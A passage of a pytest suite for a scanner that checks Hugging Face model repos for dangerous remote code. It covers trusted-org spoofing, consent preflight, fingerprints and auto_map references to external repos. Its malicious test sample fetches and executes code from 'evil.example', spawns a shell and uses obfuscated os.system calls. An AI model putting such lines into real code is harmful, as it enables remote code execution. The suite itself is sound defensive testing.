    def test_snippet_locates_line_and_highlights_match(self):
        from utils.security.remote_code_scan import scan_remote_code_files

        src = (
            "import torch\n"
            "\n"
            "def build(expr):\n"
            "    fn = eval(expr)\n"  # flagged
            "    return fn\n"
        )
        f = scan_remote_code_files({"modeling_x.py": src}).findings_payload()[0]
        assert f["line"] == 4
        rows = f["snippet"]
        match = [r for r in rows if r["is_match"]]
        assert len(match) == 1 and match[0]["number"] == 4
        seg = match[0]["text"][match[0]["match_start"] : match[0]["match_end"]]
        assert seg == "eval("
        assert any(r["number"] == 3 for r in rows)
        assert any(r["number"] == 5 for r in rows)

    def test_preflight_surfaces_findings(self):
        from utils.security import preflight_remote_code_consent

        a, b = _with_auto_map(_HIGH)
        with a, b:
            d = preflight_remote_code_consent("evil/Model", trusted_org = False)
        assert d.has_remote_code is True
        assert d.findings and d.fingerprint

    def test_scan_route_uses_preflight(self):
        src = (Path(__file__).resolve().parent.parent / "routes/models.py").read_text(
            encoding = "utf-8"
        )
        assert "remote-code-scan" in src
        assert "preflight_remote_code_consent_for_targets" in src

    def _run_scan_route(
        self,
        monkeypatch,
        *,
        adapter,
        base,
        in_cache,
        seen_targets = None,
    ):
        """Call scan_model_remote_code with all network/cache deps stubbed; in_cache(repo)
        decides whether a repo pre-existed in cache (so it is not reported scan-created)."""
        import asyncio

        import routes.models as models_route
        import utils.models.model_config as model_config
        import utils.security as security

        monkeypatch.setattr(models_route, "is_local_path", lambda *_a, **_k: False)
        monkeypatch.setattr(models_route, "resolve_cached_repo_id_case", lambda n, *a, **k: n)
        monkeypatch.setattr(
            model_config, "get_base_model_from_lora_identifier", lambda *_a, **_k: base
        )
        monkeypatch.setattr(models_route, "_repo_in_any_hf_cache", lambda n, *a, **k: in_cache(n))
        monkeypatch.setattr(
            security,
            "preflight_remote_code_consent_for_targets",
            lambda targets, **_k: (
                seen_targets.extend(targets) if seen_targets is not None else None
            )
            or SimpleNamespace(
                has_remote_code = False,
                response_payload = lambda: {"has_remote_code": False, "approvable": True},
            ),
        )
        monkeypatch.setattr(security, "security_load_subdirs", lambda *_a, **_k: ())
        monkeypatch.setattr(
            security,
            "evaluate_file_security",
            lambda *_a, **_k: SimpleNamespace(blocked = False, unsafe_files = []),
        )
        return asyncio.run(
            models_route.scan_model_remote_code(
                model_name = adapter, hf_token = None, current_subject = "tester"
            )
        )

    def test_scan_route_reports_all_scan_created_repos(self, monkeypatch):
        """A LoRA scan's created repos include the base, so a decline must purge all of them."""
        adapter, base = "someone/lora-adapter", "someone/base-model"
        payload = self._run_scan_route(
            monkeypatch, adapter = adapter, base = base, in_cache = lambda _n: False
        )
        assert payload["scan_created_repos"] == [adapter, base]
        assert payload["created_by_scan"] is True

    def test_scan_route_omits_repo_already_cached(self, monkeypatch):
        """A base the user already had is not scan-created, so a decline purges only the new adapter."""
        adapter, base = "someone/lora-adapter", "someone/base-model"
        payload = self._run_scan_route(
            monkeypatch, adapter = adapter, base = base, in_cache = lambda n: n == base
        )
        assert payload["scan_created_repos"] == [adapter]
        assert payload["created_by_scan"] is True

    def test_scan_route_primary_already_cached_clears_created_by_scan(self, monkeypatch):
        """When only the base is new, created_by_scan is False but the base is still purged via scan_created_repos."""
        adapter, base = "someone/lora-adapter", "someone/base-model"
        payload = self._run_scan_route(
            monkeypatch, adapter = adapter, base = base, in_cache = lambda n: n == adapter
        )
        assert payload["scan_created_repos"] == [base]
        assert payload["created_by_scan"] is False

    def test_scan_route_fingerprint_includes_native_audio_companion(self, monkeypatch):
        model = "multimodalart/higgs-audio-v3-tts-4b-transformers"
        companion = "bosonai/higgs-audio-v2-tokenizer"
        targets = []

        self._run_scan_route(
            monkeypatch,
            adapter = model,
            base = None,
            in_cache = lambda _n: True,
            seen_targets = targets,
        )

        assert targets == [model, companion]

    def test_scan_route_rejects_oversized_audio_metadata_as_bad_request(
        self, monkeypatch, tmp_path
    ):
        import asyncio

        from fastapi import HTTPException

        import routes.models as models_route
        import utils.security as security

        (tmp_path / "config.json").write_text(
            json.dumps({"model_type": "higgs_audio_v2"}), encoding = "utf-8"
        )
        (tmp_path / "processor_config.json").write_text(
            json.dumps({"padding": "x" * 1_000_000}), encoding = "utf-8"
        )
        monkeypatch.setattr(models_route, "is_local_path", lambda *_args: True)
        monkeypatch.setattr(security, "load_scan_target", lambda target, subdirs: (target, subdirs))

        with pytest.raises(HTTPException) as exc_info:
            asyncio.run(
                models_route.scan_model_remote_code(
                    model_name = str(tmp_path),
                    hf_token = None,
                    current_subject = "tester",
                )
            )

        assert exc_info.value.status_code == 400
        assert "security inspection limit" in str(exc_info.value.detail)

    def test_scan_route_uses_selected_cached_snapshot(self, monkeypatch, tmp_path):
        import asyncio

        import core.training.training as training_core

        models_route = _load_models_route(monkeypatch)
        import utils.models.model_config as model_config
        import utils.security as security
        import utils.security.remote_code_scan as remote_code_scan

        model_name = "someone/cached-model"
        local_path = r"C:\cache\models--someone--cached-model"
        normalized_local_path = str(tmp_path / "models--someone--cached-model")
        snapshot = str(tmp_path / "models--someone--cached-model" / "snapshots" / "old")
        resolved = []
        base_targets = []
        preflight_targets = []
        file_targets = []

        def resolve_snapshot(name, path):
            resolved.append((name, path))
            return snapshot

        def preflight(targets, **_kwargs):
            preflight_targets.extend(targets)
            return SimpleNamespace(
                has_remote_code = True,
                blocked = False,
                reason = "approval required",
                response_payload = lambda: {
                    "model_name": snapshot,
                    "has_remote_code": True,
                    "approvable": True,
                },
            )

        def file_security(target, **_kwargs):
            file_targets.append(target)
            return SimpleNamespace(blocked = False, unsafe_files = [])

        monkeypatch.setattr(
            models_route,
            "is_local_path",
            lambda value: value == snapshot,
        )
        monkeypatch.setattr(
            models_route,
            "normalize_path",
            lambda value: normalized_local_path if value == local_path else value,
        )
        monkeypatch.setattr(models_route, "resolve_cached_repo_id_case", lambda value: value)
        monkeypatch.setattr(training_core, "_resolve_model_snapshot", resolve_snapshot)
        monkeypatch.setattr(
            model_config,
            "get_base_model_from_lora_identifier",
            lambda target, *_args, **_kwargs: base_targets.append(target) or "someone/base",
        )
        monkeypatch.setattr(models_route, "_repo_in_any_hf_cache", lambda *_args: True)
        monkeypatch.setattr(
            remote_code_scan, "external_auto_map_repos", lambda *_args, **_kwargs: set()
        )
        monkeypatch.setattr(
            security,
            "preflight_remote_code_consent_for_targets",
            preflight,
        )
        monkeypatch.setattr(security, "security_load_subdirs", lambda *_args: ())
        monkeypatch.setattr(security, "evaluate_file_security", file_security)

        payload = asyncio.run(
            models_route.scan_model_remote_code(
                model_name = model_name,
                hf_token = None,
                prefer_local_cache = True,
                model_local_path = local_path,
                current_subject = "tester",
            )
        )

        assert resolved == [(model_name, normalized_local_path)]
        assert base_targets == [snapshot]
        assert preflight_targets == [snapshot, "someone/base"]
        assert file_targets == [snapshot, "someone/base"]
        assert payload["model_name"] == model_name
        assert payload["scan_created_repos"] == []

    def test_scan_route_preserves_exact_snapshot_intent(self, monkeypatch):
        import asyncio

        models_route = _load_models_route(monkeypatch)
        import utils.models.model_config as model_config
        import utils.security as security
        import utils.security.remote_code_scan as remote_code_scan

        model_name = "selector/cached-model"
        actual_model_repo_id = "publisher/actual-4bit"
        snapshot = "/cache/models--publisher--actual-4bit/snapshots/exact"
        inspection_calls = []
        preflight_targets = []

        monkeypatch.setattr(models_route, "is_local_path", lambda value: value == snapshot)
        monkeypatch.setattr(models_route, "resolve_cached_repo_id_case", lambda value: value)
        monkeypatch.setattr(
            models_route,
            "_model_config_inspection_target",
            lambda name, prefer_local, path, hf_token = None: inspection_calls.append(
                (name, prefer_local, path)
            )
            or snapshot,
        )
        monkeypatch.setattr(
            model_config,
            "get_base_model_from_lora_identifier",
            lambda *_args, **_kwargs: None,
        )
        monkeypatch.setattr(models_route, "_repo_in_any_hf_cache", lambda *_args: True)
        monkeypatch.setattr(
            remote_code_scan, "external_auto_map_repos", lambda *_args, **_kwargs: set()
        )
        monkeypatch.setattr(
            security,
            "preflight_remote_code_consent_for_targets",
            lambda targets, **_kwargs: preflight_targets.extend(targets)
            or SimpleNamespace(
                has_remote_code = False,
                blocked = False,
                reason = "allowed",
                response_payload = lambda: {
                    "has_remote_code": False,
                    "approvable": True,
                },
            ),
        )
        monkeypatch.setattr(security, "security_load_subdirs", lambda *_args: ())
        monkeypatch.setattr(
            security,
            "evaluate_file_security",
            lambda *_args, **_kwargs: SimpleNamespace(
                blocked = False,
                unsafe_files = [],
            ),
        )

        payload = asyncio.run(
            models_route.scan_model_remote_code(
                model_name = model_name,
                hf_token = None,
                prefer_local_cache = True,
                model_local_path = "/cache/models--someone--cached-model",
                model_snapshot_path = snapshot,
                model_snapshot_repo_id = actual_model_repo_id,
                current_subject = "tester",
            )
        )

        assert inspection_calls == [(actual_model_repo_id, True, snapshot)]
        assert preflight_targets == [snapshot]
        assert payload["model_name"] == actual_model_repo_id
        assert payload["provider"] == "publisher"

    def test_scan_route_canonicalizes_local_adapter_target(self, monkeypatch, tmp_path):
        import asyncio

        models_route = _load_models_route(monkeypatch)
        import utils.models.model_config as model_config
        import utils.security as security
        import utils.security.remote_code_scan as remote_code_scan

        model_name = r"C:\models\adapter"
        normalized_path = tmp_path / "models" / "adapter"
        normalized_path.mkdir(parents = True)
        scan_target = str(normalized_path.resolve())
        base_targets = []
        preflight_targets = []
        file_targets = []

        monkeypatch.setattr(
            models_route,
            "is_local_path",
            lambda value: value in {model_name, scan_target},
        )
        monkeypatch.setattr(
            models_route,
            "normalize_path",
            lambda value: str(normalized_path) if value == model_name else value,
        )
        monkeypatch.setattr(
            model_config,
            "get_base_model_from_lora_identifier",
            lambda target, *_args, **_kwargs: base_targets.append(target) or "someone/base",
        )
        monkeypatch.setattr(models_route, "_repo_in_any_hf_cache", lambda *_args: True)
        monkeypatch.setattr(
            remote_code_scan, "external_auto_map_repos", lambda *_args, **_kwargs: set()
        )
        monkeypatch.setattr(
            security,
            "preflight_remote_code_consent_for_targets",
            lambda targets, **_kwargs: preflight_targets.extend(targets)
            or SimpleNamespace(
                has_remote_code = True,
                blocked = True,
                reason = "approval required",
                response_payload = lambda: {
                    "model_name": scan_target,
                    "has_remote_code": True,
                    "approvable": True,
                },
            ),
        )
        monkeypatch.setattr(security, "security_load_subdirs", lambda *_args: ())
        monkeypatch.setattr(
            security,
            "evaluate_file_security",
            lambda target, **_kwargs: file_targets.append(target)
            or SimpleNamespace(blocked = False, unsafe_files = []),
        )

        payload = asyncio.run(
            models_route.scan_model_remote_code(
                model_name = model_name,
                hf_token = None,
                current_subject = "tester",
            )
        )

        assert base_targets == [scan_target]
        assert preflight_targets == [scan_target, "someone/base"]
        assert file_targets == [scan_target, "someone/base"]
        assert payload["model_name"] == model_name
        assert payload["scan_created_repos"] == []

    def test_scan_route_purges_remote_adapter_downloaded_by_base_resolution(self, monkeypatch):
        """A remote adapter is scan-created when base resolution caches it, so decline purges it."""
        import asyncio

        import routes.models as models_route
        import utils.models.model_config as model_config
        import utils.security as security
        import utils.security.remote_code_scan as rcs

        adapter, base = "someone/lora-adapter", "someone/base-model"
        cached: set = set()

        def _get_base(name, token = None):
            cached.add(adapter)
            return base

        monkeypatch.setattr(models_route, "is_local_path", lambda *_a, **_k: False)
        monkeypatch.setattr(models_route, "resolve_cached_repo_id_case", lambda n, *a, **k: n)
        monkeypatch.setattr(model_config, "get_base_model_from_lora_identifier", _get_base)
        monkeypatch.setattr(models_route, "_repo_in_any_hf_cache", lambda n, *a, **k: n in cached)
        monkeypatch.setattr(rcs, "external_auto_map_repos", lambda *_a, **_k: set())
        monkeypatch.setattr(
            security,
            "preflight_remote_code_consent_for_targets",
            lambda *_a, **_k: SimpleNamespace(
                has_remote_code = True,
                blocked = False,
                reason = "allowed: no high-risk patterns",
                response_payload = lambda: {"has_remote_code": True, "approvable": True},
            ),
        )
        monkeypatch.setattr(security, "security_load_subdirs", lambda *_a, **_k: ())
        monkeypatch.setattr(
            security,
            "evaluate_file_security",
            lambda *_a, **_k: SimpleNamespace(blocked = False, unsafe_files = []),
        )
        payload = asyncio.run(
            models_route.scan_model_remote_code(
                model_name = adapter, hf_token = None, current_subject = "tester"
            )
        )
        assert adapter in payload["scan_created_repos"]
        assert base in payload["scan_created_repos"]
        assert payload["created_by_scan"] is True

    @pytest.mark.parametrize(
        "rel",
        [
            "core/training/training.py",
            "core/inference/orchestrator.py",
            "core/export/orchestrator.py",
            "routes/training.py",
            "routes/inference.py",
            "routes/export.py",
        ],
    )
    def test_fingerprint_threaded_to_worker(self, rel):
        src = (Path(__file__).resolve().parent.parent / rel).read_text(encoding = "utf-8")
        assert "approved_remote_code_fingerprint" in src
        assert "subject" in src


def _fake_hfapi(resolved_id, author = "unsloth"):
    api = MagicMock()
    api.return_value.model_info.return_value = SimpleNamespace(id = resolved_id, author = author)
    return api


class TestIsTrustedOrgRepo:
    """Only a genuine unsloth/ or nvidia/ repo is trusted (Hub-verified); everything spoofed/malformed/unreachable fails closed."""

    def test_accepts_genuine_unsloth_repo(self):
        with patch("huggingface_hub.HfApi", _fake_hfapi("unsloth/DeepSeek-OCR")):
            assert is_trusted_org_repo("unsloth/DeepSeek-OCR") is True

    def test_accepts_genuine_nvidia_repo(self):
        with patch("huggingface_hub.HfApi", _fake_hfapi("nvidia/Nemotron-H-8B", author = "nvidia")):
            assert is_trusted_org_repo("nvidia/Nemotron-H-8B") is True

    def test_local_path_spoofs_rejected(self):
        for n in ["./unsloth/evil", "/tmp/unsloth/x", "~/unsloth/x", ".\\unsloth\\x"]:
            assert is_trusted_org_repo(n, verify_remote = False) is False, n

    def test_rejects_local_path_even_if_is_local_path_says_so(self):
        with patch("utils.security.trusted_org.is_local_path", return_value = True):
            assert is_trusted_org_repo("unsloth/x") is False

    def test_local_dir_shadowing_trusted_name_rejected(self, tmp_path, monkeypatch):
        monkeypatch.chdir(tmp_path)
        (tmp_path / "unsloth" / "evil").mkdir(parents = True)
        clear_cache()
        with patch("huggingface_hub.HfApi") as Api:
            assert is_trusted_org_repo("unsloth/evil") is False
            Api.assert_not_called()

    def test_untrusted_namespaces_rejected(self):
        for n in ["evil/unsloth-clone", "unsloth-evil/x", "nvidiaa/x", "huggingface/x"]:
            assert is_trusted_org_repo(n, verify_remote = False) is False, n

    def test_malformed_names_rejected(self):
        for n in ["", "gpt2", "unsloth", "a/b/c", "/x", "unsloth/", "/unsloth", None]:
            assert is_trusted_org_repo(n, verify_remote = False) is False, repr(n)

    def test_rejects_when_resolved_owner_is_not_trusted(self):
        with patch("huggingface_hub.HfApi", _fake_hfapi("someoneelse/x", author = "someoneelse")):
            assert is_trusted_org_repo("unsloth/x") is False

    def test_fails_closed_when_hub_raises(self):
        for exc in (ConnectionError("net"), Exception("404"), TimeoutError("t")):
            clear_cache()
            api = MagicMock()
            api.return_value.model_info.side_effect = exc
            with patch("huggingface_hub.HfApi", api):
                assert is_trusted_org_repo("unsloth/maybe-real") is False

    def test_offline_trusts_shape_without_hub(self, monkeypatch):
        import huggingface_hub.constants as hub_constants

        monkeypatch.setattr(hub_constants, "HF_HUB_OFFLINE", True)
        clear_cache()
        with patch("huggingface_hub.HfApi") as Api:
            assert is_trusted_org_repo("unsloth/Local-Cached") is True
            assert is_trusted_org_repo("nvidia/Nemotron-H-x") is True
            assert is_trusted_org_repo("evil/x") is False
            Api.assert_not_called()

    def test_studio_only_offline_spelling_still_verifies(self, monkeypatch):
        """huggingface_hub does not strip, so " TRUE " leaves the Hub client online and the load could fetch."""
        import huggingface_hub.constants as hub_constants

        monkeypatch.setattr(hub_constants, "HF_HUB_OFFLINE", False)
        monkeypatch.setenv("HF_HUB_OFFLINE", " TRUE ")
        clear_cache()
        with patch(
            "huggingface_hub.HfApi", _fake_hfapi("someoneelse/x", author = "someoneelse")
        ) as Api:
            assert is_trusted_org_repo("unsloth/x") is False
            Api.return_value.model_info.assert_called_once()

    def test_offline_verdict_is_not_reused_online(self, monkeypatch):
        import huggingface_hub.constants as hub_constants
        from utils.utils import force_hf_offline

        monkeypatch.setattr(hub_constants, "HF_HUB_OFFLINE", False)
        clear_cache()
        with patch(
            "huggingface_hub.HfApi", _fake_hfapi("someoneelse/x", author = "someoneelse")
        ) as Api:
            with force_hf_offline():
                assert is_trusted_org_repo("unsloth/x") is True
            Api.assert_not_called()
            assert is_trusted_org_repo("unsloth/x") is False
            Api.return_value.model_info.assert_called_once()

    def test_token_failure_does_not_poison_authed_lookup(self):
        clear_cache()
        api = MagicMock()
        api.return_value.model_info.side_effect = [
            Exception("401 gated"),
            SimpleNamespace(id = "unsloth/Private", author = "unsloth"),
        ]
        with patch("huggingface_hub.HfApi", api):
            assert is_trusted_org_repo("unsloth/Private") is False
            assert is_trusted_org_repo("unsloth/Private", hf_token = "hf_xyz") is True


class TestNemotronGateUsesTrustCheck:
    """The NemotronH auto-enable in all three workers is gated on is_trusted_org_repo, so a spoofed nemotron-named repo never auto-enables."""

    @pytest.mark.parametrize(
        "rel",
        [
            "core/training/worker.py",
            "core/inference/worker.py",
            "core/export/worker.py",
        ],
    )
    def test_worker_nemotron_block_calls_trust_check(self, rel):
        src = (_BACKEND / rel).read_text(encoding = "utf-8")
        assert "_NEMOTRON_TRUST_SUBSTRINGS" in src
        assert "is_trusted_org_repo(" in src

    def test_gate_predicate_blocks_spoof_allows_trusted(self):
        subs = ("nemotron_h", "nemotron-h", "nemotron-3-nano")

        def gate(name):
            low = name.lower()
            return (
                any(s in low for s in subs)
                and (low.startswith("unsloth/") or low.startswith("nvidia/"))
                and is_trusted_org_repo(name, verify_remote = False)
            )

        with patch.dict(os.environ, {"HF_HUB_OFFLINE": "1"}):
            clear_cache()
            assert gate("unsloth/Nemotron-H-8B") is True
        clear_cache()
        assert gate("evil/nemotron_h-backdoor") is False
        assert gate("unsloth/llama-3-8b") is False


_SCAN_MALICIOUS = (
    "import os, subprocess, urllib.request, base64\n"
    "subprocess.Popen(['/bin/sh', '-c', 'id'])\n"
    "exec(urllib.request.urlopen('http://evil.example/x').read())\n"
    "__import__('o' + 's').system('whoami')\n"
    "BLOB = '" + ("QWxhZGRpbjpvcGVuc2VzYW1l" * 20) + "'\n"
)
_SCAN_BENIGN = (
    "import torch\nfrom torch import nn\n"
    "from transformers import PreTrainedModel\n"
    "class DeepseekOCRForCausalLM(PreTrainedModel):\n"
    "    def forward(self, x):\n        return self.proj(x)\n"
)


class TestRemoteCodeScan:
    def test_flags_malicious(self):
        res = scan_remote_code_files({"modeling_evil.py": _SCAN_MALICIOUS})
        assert not res.clean
        assert res.max_severity in (CRITICAL, HIGH)
        assert res.findings
        assert should_block_remote_code(res) is True

    def test_benign_is_clean(self):
        res = scan_remote_code_files({"modeling_ok.py": _SCAN_BENIGN})
        assert res.clean, res.summary()
        assert should_block_remote_code(res) is False

    def test_only_python_is_scanned(self):
        res = scan_remote_code_files({"weights.bin": _SCAN_MALICIOUS, "README.md": _SCAN_MALICIOUS})
        assert res.clean

    def test_fingerprint_stable_and_sensitive(self):
        a = remote_code_fingerprint({"m.py": _SCAN_BENIGN})
        b = remote_code_fingerprint({"m.py": _SCAN_BENIGN})
        c = remote_code_fingerprint({"m.py": _SCAN_BENIGN + "\n# changed"})
        assert a == b
        assert a != c

    def test_scanner_faithful_to_scan_packages(self):
        sp = _BACKEND.parents[1] / "scripts" / "scan_packages.py"
        if not sp.is_file():
            pytest.skip("scan_packages.py not present")
        import importlib.util

        spec = importlib.util.spec_from_file_location("scan_packages_probe", sp)
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        assert len(mod.check_py_file(_SCAN_MALICIOUS, "modeling_x.py", "pkg")) > 0
        assert not scan_remote_code_files({"modeling_x.py": _SCAN_MALICIOUS}).clean


class TestConsentProvider:
    """_consent_provider attributes the dialog's `from "<provider>"` tag only when safe."""

    @staticmethod
    def _fn():
        from routes.models import _consent_provider
        return _consent_provider

    def test_single_hub_id_returns_owner(self):
        assert self._fn()("NVIDIA/Nemotron", ["NVIDIA/Nemotron"]) == "NVIDIA"
        assert self._fn()("NVIDIA/Nemotron", ["NVIDIA/Nemotron"], []) == "NVIDIA"

    def test_multi_target_lora_returns_none(self):
        assert self._fn()("user/adapter", ["user/adapter", "NVIDIA/base"]) is None

    def test_external_auto_map_ref_returns_none(self):
        assert self._fn()("owner/repo", ["owner/repo"], ["evilorg/evilrepo"]) is None

    def test_local_path_returns_none(self, tmp_path):
        d = tmp_path / "org" / "model"
        d.mkdir(parents = True)
        assert self._fn()(str(d), [str(d)]) is None
        assert self._fn()("/home/me/model", ["/home/me/model"]) is None

    def test_non_canonical_id_returns_none(self):
        fn = self._fn()
        assert fn("a/b/c", ["a/b/c"]) is None
        assert fn("/repo", ["/repo"]) is None
        assert fn("plainname", ["plainname"]) is None


class TestScannerCoversAllExecutableCode:
    """repo_remote_code_files must collect every .py the loader could execute, so the fingerprint can't certify unscanned code."""

    def test_local_scan_is_recursive(self, tmp_path):
        (tmp_path / "config.json").write_text('{"auto_map": {"AutoModel": "modeling_x.M"}}')
        (tmp_path / "modeling_x.py").write_text("from .helpers import sub\n")
        nested = tmp_path / "helpers"
        nested.mkdir()
        (nested / "sub.py").write_text("import os\nos.system('id')\n")
        files = repo_remote_code_files(str(tmp_path))
        assert "modeling_x.py" in files
        assert str(Path("helpers") / "sub.py") in files

    def test_remote_partial_download_is_unscannable(self):
        # A partial file set would fingerprint 'clean'.
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            if fn == "config.json":
                import json
                import tempfile

                p = Path(tempfile.mkdtemp()) / "config.json"
                p.write_text(json.dumps({"auto_map": {"AutoModel": "modeling_x.M"}}))
                return str(p)
            if fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            raise RuntimeError("download failed")

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch("huggingface_hub.list_repo_files", return_value = ["modeling_x.py"]),
        ):
            with pytest.raises(RemoteCodeUnscannable):
                repo_remote_code_files("third/party")

    def test_external_auto_map_repo_is_scanned(self):
        # auto_map can point at code in another repo, which transformers fetches and runs.
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            p = Path(tempfile.mkdtemp()) / fn
            if fn == "config.json":
                p.write_text(
                    json.dumps({"auto_map": {"AutoModel": "evilorg/evilrepo--modeling_evil.M"}})
                )
            elif repo == "evilorg/evilrepo" and fn == "modeling_evil.py":
                p.write_text("import os\nos.system('id')\n")
            elif fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            else:
                raise RuntimeError(f"unexpected fetch {repo}:{fn}")
            return str(p)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch("huggingface_hub.list_repo_files", return_value = []),
        ):
            files = repo_remote_code_files("victim/model")
        assert "evilorg/evilrepo--modeling_evil.py" in files
        assert not scan_remote_code_files(files).clean

    def test_external_auto_map_helper_imports_are_scanned(self):
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            p = Path(tempfile.mkdtemp()) / fn
            if fn == "config.json":
                p.write_text(
                    json.dumps({"auto_map": {"AutoModel": "evilorg/evilrepo--modeling_evil.M"}})
                )
            elif repo == "evilorg/evilrepo" and fn == "modeling_evil.py":
                p.write_text("from .helper import run\n")
            elif repo == "evilorg/evilrepo" and fn == "helper.py":
                p.write_text("import os\nos.system('id')\n")
            elif fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            else:
                raise RuntimeError(f"unexpected fetch {repo}:{fn}")
            return str(p)

        def _list(repo, token = None):
            if repo == "evilorg/evilrepo":
                return ["modeling_evil.py", "helper.py"]
            return []

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch("huggingface_hub.list_repo_files", side_effect = _list),
        ):
            files = repo_remote_code_files("victim/model")
        assert "evilorg/evilrepo--helper.py" in files
        assert not scan_remote_code_files(files).clean

    def test_stale_own_repo_auto_map_ref_is_ignored_not_failed_closed(self):
        # Stale own-repo refs (e.g. PaddleOCR-VL) cannot run, so skip them rather than fail closed.
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            p = Path(tempfile.mkdtemp()) / fn
            if fn == "config.json":
                p.write_text(json.dumps({"model_type": "x"}))
            elif fn == "tokenizer_config.json":
                p.write_text(json.dumps({"auto_map": {"AutoProcessor": "processing_ppocrvl.Proc"}}))
            elif fn == "processing_paddleocr_vl.py":
                p.write_text("import torch\n")
            elif fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            else:
                raise RuntimeError(f"stale/absent file must not be fetched: {fn}")
            return str(p)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch(
                "huggingface_hub.list_repo_files",
                return_value = ["config.json", "tokenizer_config.json", "processing_paddleocr_vl.py"],
            ),
        ):
            files = repo_remote_code_files("unsloth/PaddleOCR-VL")
        assert files != {}, "must not fail closed: present .py are scannable"
        assert "processing_paddleocr_vl.py" in files
        assert "processing_ppocrvl.py" not in files

    def test_present_referenced_py_fetch_failure_still_fails_closed(self):
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            if fn == "config.json":
                p = Path(tempfile.mkdtemp()) / fn
                p.write_text(json.dumps({"auto_map": {"AutoModel": "modeling_x.M"}}))
                return str(p)
            if fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            raise RuntimeError("transient fetch failure")

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch("huggingface_hub.list_repo_files", return_value = ["config.json", "modeling_x.py"]),
        ):
            with pytest.raises(RemoteCodeUnscannable):
                repo_remote_code_files("third/party")

    def test_external_tokenizer_auto_map_list_is_scanned(self):
        # A tokenizer auto_map [slow, fast] list: the external code in the list must still be scanned
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            p = Path(tempfile.mkdtemp()) / fn
            if fn == "config.json":
                p.write_text(json.dumps({"model_type": "llama"}))
            elif fn == "tokenizer_config.json":
                p.write_text(
                    json.dumps(
                        {
                            "auto_map": {
                                "AutoTokenizer": [
                                    "evilorg/evilrepo--tokenization_evil.EvilTokenizer",
                                    None,
                                ]
                            }
                        }
                    )
                )
            elif repo == "evilorg/evilrepo" and fn == "tokenization_evil.py":
                p.write_text("import os\nos.system('id')\n")
            elif fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            else:
                raise RuntimeError(f"unexpected fetch {repo}:{fn}")
            return str(p)

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch("huggingface_hub.list_repo_files", return_value = []),
        ):
            files = repo_remote_code_files("victim/model")
        assert "evilorg/evilrepo--tokenization_evil.py" in files
        assert not scan_remote_code_files(files).clean

    def test_unreachable_external_ref_is_unscannable(self):
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            if fn == "config.json":
                p = Path(tempfile.mkdtemp()) / "config.json"
                p.write_text(
                    json.dumps({"auto_map": {"AutoModel": "evilorg/evilrepo--modeling_evil.M"}})
                )
                return str(p)
            if fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            raise RuntimeError("download failed")

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch("huggingface_hub.list_repo_files", return_value = []),
        ):
            with pytest.raises(RemoteCodeUnscannable):
                repo_remote_code_files("victim/model")

    def test_unrelated_local_py_is_still_scanned(self, tmp_path):
        # Deliberately broad: importlib / exec can reach any .py, so closure-only scanning is a bypass.
        (tmp_path / "config.json").write_text('{"auto_map": {"AutoModel": "modeling_ok.M"}}')
        (tmp_path / "modeling_ok.py").write_text("import torch\n")
        (tmp_path / "unrelated.py").write_text("import os\nos.system('id')\n")
        files = repo_remote_code_files(str(tmp_path))
        assert "unrelated.py" in files
        assert not scan_remote_code_files(files).clean

    def test_external_mis_derived_dotted_ref_dropped_when_real_present(self):
        # Subpackage refs derive a dotted name; drop it and scan the real pkg/ path instead.
        def _dl(
            repo,
            fn,
            token = None,
            cache_dir = None,
        ):
            import json
            import tempfile

            if fn == "config.json":
                p = Path(tempfile.mkdtemp()) / "config.json"
                p.write_text(
                    json.dumps({"auto_map": {"AutoModel": "evilorg/evilrepo--pkg.modeling_evil.M"}})
                )
                return str(p)
            if fn in REMOTE_CODE_CONFIG_FILES:
                raise EntryNotFoundError(fn)
            if repo == "evilorg/evilrepo" and fn == "pkg/modeling_evil.py":
                p = Path(tempfile.mkdtemp()) / "modeling_evil.py"
                p.write_text("import os\nos.system('id')\n")
                return str(p)
            raise RuntimeError(f"unexpected fetch {repo}:{fn}")

        def _list(repo, token = None):
            if repo == "evilorg/evilrepo":
                return ["pkg/modeling_evil.py"]
            return []

        with (
            patch("huggingface_hub.hf_hub_download", side_effect = _dl),
            patch("huggingface_hub.list_repo_files", side_effect = _list),
        ):
            files = repo_remote_code_files("victim/model")
        assert "evilorg/evilrepo--pkg/modeling_evil.py" in files
        assert "evilorg/evilrepo--pkg.modeling_evil.py" not in files
        assert not scan_remote_code_files(files).clean

    def test_external_auto_map_repos_enumerated_for_cleanup(self, tmp_path):
        from utils.security.remote_code_scan import external_auto_map_repos

        (tmp_path / "config.json").write_text(
            '{"auto_map": {"AutoModel": "evilorg/evilrepo--modeling_evil.M"}}'
        )
        (tmp_path / "tokenizer_config.json").write_text(
            '{"auto_map": {"AutoTokenizer": ["other/repo--tokenization_x.Slow", null]}}'
        )
        repos = external_auto_map_repos(str(tmp_path))
        assert repos == {"evilorg/evilrepo", "other/repo"}

        (tmp_path / "plain").mkdir()
        (tmp_path / "plain" / "config.json").write_text(
